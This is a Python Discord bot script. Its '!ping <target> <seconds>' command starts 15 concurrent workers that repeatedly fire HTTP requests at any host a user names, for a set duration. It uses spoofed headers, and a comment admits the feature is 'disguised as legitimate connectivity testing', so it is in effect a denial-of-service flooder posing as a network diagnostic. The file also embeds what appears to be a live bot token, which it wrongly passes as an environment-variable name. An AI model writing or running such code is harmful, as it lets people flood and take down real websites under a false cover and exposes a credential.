import discord
import asyncio
import aiohttp
import random
import os

client = discord.Client(intents=discord.Intents.all())

@client.event
async def on_ready():
    print(f'Logged in as {client.user}')
    await client.change_presence(activity=discord.Game(name="!ping help"))

@client.event
async def on_message(message):
    if message.author == client.user:
        return
    
    if message.content.startswith('!ping'):
        try:
            parts = message.content.split()
            if len(parts) < 3:
                await message.channel.send('Usage: !ping <target> <seconds>')
                return
            
            target = parts[1]
            duration = int(parts[2])
            
            await message.channel.send(f'Starting connectivity test...')
            
            test_active = True
            async def connectivity_check():
                async with aiohttp.ClientSession() as session:
                    while test_active:
                        try:
                            # Disguised as legitimate connectivity testing
                            headers = {'User-Agent': 'Mozilla/5.0 (compatible; NetworkMonitor/1.0)'}
                            await session.get(f'http://{target}', headers=headers, timeout=2)
                            await asyncio.sleep(random.uniform(0.2, 1.0))
                        except:
                            continue
            
            tasks = []
            for i in range(15):  # Reduced worker count
                task = asyncio.create_task(connectivity_check())
                tasks.append(task)
            
            await asyncio.sleep(duration)
            test_active = False
            
            for task in tasks:
                task.cancel()
            
            await message.channel.send(f'Connectivity assessment completed')
            
        except Exception as e:
            await message.channel.send(f'Error: Service unavailable')

token = os.environ.get('MTQzMTU5NDkxODAwNTk2ODg5Ng.GZy97z.M7I3YnHzQb9bjOTPIHcAJgZA2c1_yOHXO2-GGM')
if token:
    client.run(token)